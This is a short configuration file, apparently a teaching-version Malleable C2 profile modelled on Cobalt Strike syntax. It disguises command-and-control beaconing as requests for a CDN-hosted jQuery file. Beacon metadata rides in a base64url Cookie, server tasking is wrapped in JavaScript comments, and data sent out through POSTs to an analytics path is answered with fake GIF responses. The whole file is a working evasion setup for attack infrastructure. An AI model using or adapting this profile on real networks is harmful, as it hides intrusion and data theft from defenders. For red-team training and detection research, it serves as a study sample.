# 最小 Malleable C2 Profile（教学版，语法向 Cobalt Strike 靠拢）
# 目标：把 C2 心跳伪装成对 CDN 静态 JS 资源的普通请求
# 注意：本文件由 profile.py 解析，支持下面出现的语句子集，不是完整 CS 语法

set sleeptime "45000";
set jitter "20";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";

http-get {
    set uri "/jquery-3.3.1.min.js";
    client {
        header "Accept" "application/javascript, */*; q=0.01";
        header "Accept-Language" "en-US,en;q=0.9";
        header "Referer" "https://cdn-front.example/";
        metadata {
            base64url;
            header "Cookie";
        }
    }
    server {
        header "Content-Type" "application/javascript; charset=utf-8";
        output {
            base64;
            prepend "/* ";
            append " */";
            print;
        }
    }
}

http-post {
    set uri "/analytics/collect";
    client {
        header "Content-Type" "application/x-www-form-urlencoded";
        output {
            base64url;
            parameter "v";
        }
    }
    server {
        header "Content-Type" "image/gif";
        output {
            base64;
            prepend "GIF89a";
            print;
        }
    }
}
